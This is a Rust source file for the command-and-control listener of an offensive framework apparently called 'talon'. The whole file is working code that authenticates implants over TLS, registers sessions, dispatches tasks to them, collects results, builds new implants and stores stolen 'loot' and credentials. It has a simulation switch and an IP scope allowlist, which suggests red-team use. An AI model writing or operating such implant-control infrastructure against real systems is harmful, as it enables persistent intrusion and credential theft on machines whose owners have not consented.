//! The C2 listener: binds a TLS socket, authenticates implants with their
//! per-build keys, and hands connected sessions to the operator.

use std::collections::HashMap;
use std::net::SocketAddr;
use std::sync::{Arc, Condvar, Mutex, OnceLock};
use std::thread::JoinHandle;
use std::time::{Duration, Instant, SystemTime, UNIX_EPOCH};

use tokio::net::TcpListener;
use tokio::runtime::Runtime;
use tokio_rustls::TlsAcceptor;

use super::certs::ServerIdentity;
use super::error::C2Error;
use super::implant::{build_implant, Implant};
use super::keys::{random_nonce, verify_nonce};
use super::loot::{C2Credential, LootItem};
use super::profile::C2Profile;
use super::protocol::{read_msg, write_msg, WireMsg};
use super::session::{C2Session, SessionMode, SessionSummary, TaskStatus};
use super::state::{SessionInner, SharedState};
use super::tls::server_config;
use super::transport::Transport;

static REGISTRY: OnceLock<Mutex<HashMap<String, Arc<C2Listener>>>> = OnceLock::new();

pub struct C2Listener {
    shared: Arc<Mutex<SharedState>>,
    cv: Arc<Condvar>,
    host: String,
    port: u16,
    identity: ServerIdentity,
    transport: Transport,
    _handle: Option<JoinHandle<()>>,
}

impl std::fmt::Debug for C2Listener {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.debug_struct("C2Listener")
            .field("transport", &self.transport)
            .field("addr", &self.local_addr())
            .finish()
    }
}

impl C2Listener {
    /// Bind a listener for `transport` on `host:port`, generating fresh identity.
    pub fn bind(transport: Transport, host: &str, port: u16) -> Result<Arc<Self>, C2Error> {
        let identity = ServerIdentity::generate(transport)?;
        Self::bind_with_identity(transport, host, port, identity)
    }

    /// Bind a listener using an identity produced earlier (e.g. by `generate_implant`).
    pub fn bind_with_identity(
        transport: Transport,
        host: &str,
        port: u16,
        identity: ServerIdentity,
    ) -> Result<Arc<Self>, C2Error> {
        let shared = Arc::new(Mutex::new(SharedState::new()));
        let cv = Arc::new(Condvar::new());
        let tls_config = server_config(&identity)?;
        let acceptor = TlsAcceptor::from(tls_config);

        let std_listener =
            std::net::TcpListener::bind((host, port)).map_err(|e| C2Error::Io(e.to_string()))?;
        std_listener
            .set_nonblocking(true)
            .map_err(|e| C2Error::Io(e.to_string()))?;
        let bound_port = std_listener
            .local_addr()
            .map_err(|e| C2Error::Io(e.to_string()))?
            .port();
        let shared2 = Arc::clone(&shared);
        let cv2 = Arc::clone(&cv);
        let handle = std::thread::Builder::new()
            .name("talon-c2-listener".to_string())
            .spawn(move || {
                let rt = match Runtime::new() {
                    Ok(rt) => rt,
                    Err(_) => return,
                };
                rt.block_on(async move {
                    let tokio_listener = match tokio::net::TcpListener::from_std(std_listener) {
                        Ok(listener) => listener,
                        Err(_) => return,
                    };
                    accept_loop(tokio_listener, acceptor, shared2, cv2).await;
                });
            })
            .map_err(|e| C2Error::Io(e.to_string()))?;

        let listener = Arc::new(C2Listener {
            shared,
            cv,
            host: host.to_string(),
            port: bound_port,
            identity,
            transport,
            _handle: Some(handle),
        });
        registry()
            .lock()
            .unwrap()
            .insert(format!("{}:{}", host, bound_port), Arc::clone(&listener));
        Ok(listener)
    }

    pub fn transport(&self) -> Transport {
        self.transport
    }

    pub fn host(&self) -> &str {
        &self.host
    }

    pub fn port(&self) -> u16 {
        self.port
    }

    pub fn local_addr(&self) -> String {
        format!("{}:{}", self.host, self.port)
    }

    /// Build a unique-key implant bound to this listener.
    pub fn implant(&self, platform: &str, arch: &str) -> Result<Implant, C2Error> {
        {
            let guard = self.shared.lock().unwrap();
            if guard.simulation {
                return Err(C2Error::Simulation(
                    "implant generation refused; no binary was emitted".to_string(),
                ));
            }
        }
        let profile = C2Profile {
            transport: self.transport,
            platform: platform.to_string(),
            arch: arch.to_string(),
            host: self.host.clone(),
            port: self.port,
            ..C2Profile::default()
        };
        let imp = build_implant(&profile, &self.identity)?;
        let mut guard = self.shared.lock().unwrap();
        guard
            .allowed_keys
            .insert(imp.fingerprint.clone(), imp.public_key_der.clone());
        Ok(imp)
    }

    /// Authorise a pre-built implant (from `generate_implant`) to connect to
    /// this listener. The listener must already trust the implant's TLS
    /// identity; this registers its signing key so authentication succeeds.
    pub fn allow(&self, implant: &Implant) {
        let mut guard = self.shared.lock().unwrap();
        guard
            .allowed_keys
            .insert(implant.fingerprint.clone(), implant.public_key_der.clone());
    }

    pub fn list_sessions(&self) -> Vec<SessionSummary> {
        let guard = self.shared.lock().unwrap();
        guard
            .sessions
            .values()
            .map(|s| SessionSummary {
                id: s.id,
                mode: s.mode,
                peer: s.peer.clone(),
                fingerprint: s.fingerprint.clone(),
                connected: s.connected,
            })
            .collect()
    }

    /// Get a handle to a session without changing its mode.
    pub fn session(&self, id: u64) -> Result<C2Session, C2Error> {
        {
            let guard = self.shared.lock().unwrap();
            if !guard.sessions.contains_key(&id) {
                return Err(C2Error::NotConnected(format!("no session {id}")));
            }
        }
        Ok(C2Session::new(
            Arc::clone(&self.shared),
            Arc::clone(&self.cv),
            id,
        ))
    }

    /// Focus a session (set it to Interact) and return its handle.
    pub fn interact(&self, id: u64) -> Result<C2Session, C2Error> {
        let session = self.session(id)?;
        session.interact()?;
        Ok(session)
    }

    /// Block until a new implant connects, then return its session.
    pub fn accept(&self) -> Result<C2Session, C2Error> {
        self.accept_timeout(Duration::from_secs(120))
    }

    /// Block until a new implant connects or `timeout` elapses.
    pub fn accept_timeout(&self, timeout: Duration) -> Result<C2Session, C2Error> {
        let deadline = Instant::now() + timeout;
        let mut guard = self.shared.lock().unwrap();
        let before = guard.sessions.len();
        loop {
            if guard.sessions.len() > before {
                let id = guard.sessions.keys().copied().max().unwrap_or(1);
                let session = C2Session::new(Arc::clone(&self.shared), Arc::clone(&self.cv), id);
                return Ok(session);
            }
            let now = Instant::now();
            if now >= deadline {
                return Err(C2Error::TimedOut(format!(
                    "no implant connected within {}s",
                    timeout.as_secs()
                )));
            }
            let (g, _) = self.cv.wait_timeout(guard, deadline - now).unwrap();
            guard = g;
        }
    }

    pub fn loot(&self) -> Vec<LootItem> {
        self.shared.lock().unwrap().loot.list()
    }

    pub fn creds(&self) -> Vec<C2Credential> {
        self.shared.lock().unwrap().creds.clone()
    }

    pub fn add_credential(
        &self,
        username: &str,
        password: &str,
        host: &str,
        note: &str,
    ) -> Result<u64, C2Error> {
        let mut guard = self.shared.lock().unwrap();
        let id = guard.creds.len() as u64;
        guard.creds.push(C2Credential {
            id,
            username: username.to_string(),
            password: password.to_string(),
            host: host.to_string(),
            source: self.local_addr(),
            note: note.to_string(),
        });
        Ok(id)
    }

    pub fn simulation(&self) -> bool {
        self.shared.lock().unwrap().simulation
    }

    pub fn set_simulation(&self, on: bool) {
        self.shared.lock().unwrap().simulation = on;
    }

    pub fn scope(&self) -> Vec<String> {
        self.shared.lock().unwrap().scope.clone()
    }

    pub fn set_scope(&self, allow: Vec<String>) {
        self.shared.lock().unwrap().scope = allow;
    }

    pub fn close(&self) {
        {
            let mut guard = self.shared.lock().unwrap();
            guard.closed = true;
        }
        self.cv.notify_all();
        registry().lock().unwrap().remove(&self.local_addr());
        let _ = std::net::TcpStream::connect(self.local_addr());
    }
}

fn registry() -> &'static Mutex<HashMap<String, Arc<C2Listener>>> {
    REGISTRY.get_or_init(|| Mutex::new(HashMap::new()))
}

/// Retrieve a listener created earlier by address, if it is still running.
pub fn c2_listener_for(host: &str, port: u16) -> Option<Arc<C2Listener>> {
    registry()
        .lock()
        .unwrap()
        .get(&format!("{host}:{port}"))
        .cloned()
}

async fn accept_loop(
    listener: TcpListener,
    acceptor: TlsAcceptor,
    shared: Arc<Mutex<SharedState>>,
    cv: Arc<Condvar>,
) {
    loop {
        let accepted = listener.accept().await;
        let (tcp, peer) = match accepted {
            Ok(a) => a,
            Err(_) => {
                if shared.lock().unwrap().closed {
                    break;
                }
                continue;
            }
        };
        {
            let guard = shared.lock().unwrap();
            if guard.closed {
                break;
            }
            if !scope_allows(&guard.scope, &peer) {
                drop(guard);
                continue;
            }
        }
        let acceptor = acceptor.clone();
        let shared = Arc::clone(&shared);
        let cv = Arc::clone(&cv);
        tokio::spawn(async move {
            match acceptor.accept(tcp).await {
                Ok(tls) => {
                    let _ = handle_session(tls, peer, shared, cv).await;
                }
                Err(e) => eprintln!("talon c2: TLS handshake failed for {peer}: {e}"),
            }
        });
    }
}

fn scope_allows(scope: &[String], peer: &SocketAddr) -> bool {
    if scope.is_empty() {
        return true;
    }
    let ip = peer.ip().to_string();
    scope.iter().any(|s| s == &ip)
}

async fn handle_session(
    mut stream: tokio_rustls::server::TlsStream<tokio::net::TcpStream>,
    peer: SocketAddr,
    shared: Arc<Mutex<SharedState>>,
    cv: Arc<Condvar>,
) -> Result<(), C2Error> {
    let (fingerprint, build_id) = match read_msg(&mut stream).await? {
        WireMsg::Hello {
            fingerprint,
            build_id,
        } => (fingerprint, build_id),
        _ => {
            write_msg(
                &mut stream,
                &WireMsg::Denied {
                    reason: "expected hello".to_string(),
                },
            )
            .await?;
            return Err(C2Error::Protocol("expected hello".to_string()));
        }
    };

    let public_key_der = {
        let guard = shared.lock().unwrap();
        guard.allowed_keys.get(&fingerprint).cloned()
    };
    let public_key_der = match public_key_der {
        Some(p) => p,
        None => {
            write_msg(
                &mut stream,
                &WireMsg::Denied {
                    reason: "unknown implant fingerprint".to_string(),
                },
            )
            .await?;
            return Err(C2Error::Scope("unknown implant fingerprint".to_string()));
        }
    };

    let nonce = random_nonce();
    let nonce_hex = hex::encode(nonce);
    write_msg(
        &mut stream,
        &WireMsg::Challenge {
            nonce: nonce_hex.clone(),
        },
    )
    .await?;

    let signature = match read_msg(&mut stream).await? {
        WireMsg::Auth { nonce, signature } if nonce == nonce_hex => signature,
        _ => {
            write_msg(
                &mut stream,
                &WireMsg::Denied {
                    reason: "bad auth message".to_string(),
                },
            )
            .await?;
            return Err(C2Error::Protocol("bad auth message".to_string()));
        }
    };

    if !verify_nonce(&public_key_der, &nonce, &signature) {
        write_msg(
            &mut stream,
            &WireMsg::Denied {
                reason: "signature verification failed".to_string(),
            },
        )
        .await?;
        return Err(C2Error::Scope("signature verification failed".to_string()));
    }

    let session_id = {
        let mut guard = shared.lock().unwrap();
        let id = guard.next_session_id;
        guard.next_session_id += 1;
        guard.sessions.insert(
            id,
            SessionInner {
                id,
                mode: SessionMode::Background,
                peer: peer.to_string(),
                fingerprint: fingerprint.clone(),
                connected_at: unix_now(),
                connected: true,
                outgoing: Default::default(),
            },
        );
        id
    };

    write_msg(&mut stream, &WireMsg::AuthOk { session_id }).await?;
    cv.notify_all();

    let _ = build_id;
    let result = session_loop(&mut stream, session_id, &shared, &cv).await;

    {
        let mut guard = shared.lock().unwrap();
        if let Some(s) = guard.sessions.get_mut(&session_id) {
            s.connected = false;
        }
    }
    cv.notify_all();
    result
}

async fn session_loop(
    stream: &mut tokio_rustls::server::TlsStream<tokio::net::TcpStream>,
    session_id: u64,
    shared: &Arc<Mutex<SharedState>>,
    cv: &Arc<Condvar>,
) -> Result<(), C2Error> {
    loop {
        let msg = read_msg(stream).await?;
        match msg {
            WireMsg::TaskPoll => {
                let outgoing = {
                    let mut guard = shared.lock().unwrap();
                    let session = match guard.sessions.get_mut(&session_id) {
                        Some(s) => s,
                        None => return Ok(()),
                    };
                    session.outgoing.pop_front()
                };
                match outgoing {
                    Some(task) => {
                        {
                            let mut guard = shared.lock().unwrap();
                            if let Some(t) = guard.tasks.get_mut(&task.id) {
                                t.status = TaskStatus::Running;
                            }
                        }
                        write_msg(
                            stream,
                            &WireMsg::Task {
                                id: task.id,
                                op: task.op,
                                args: task.args,
                            },
                        )
                        .await?;
                    }
                    None => {
                        write_msg(stream, &WireMsg::NoTask).await?;
                    }
                }
            }
            WireMsg::TaskResult { id, evidence } => {
                let status = if evidence.exit == 0 {
                    TaskStatus::Done
                } else {
                    TaskStatus::Failed
                };
                let mut guard = shared.lock().unwrap();
                if let Some(t) = guard.tasks.get_mut(&id) {
                    t.result = Some(evidence);
                    t.status = status;
                }
                drop(guard);
                cv.notify_all();
            }
            WireMsg::Shutdown => return Ok(()),
            WireMsg::Denied { reason } => return Err(C2Error::Protocol(reason)),
            _ => return Err(C2Error::Protocol("unexpected message".to_string())),
        }
    }
}

fn unix_now() -> u64 {
    SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map(|d| d.as_secs())
        .unwrap_or(0)
}
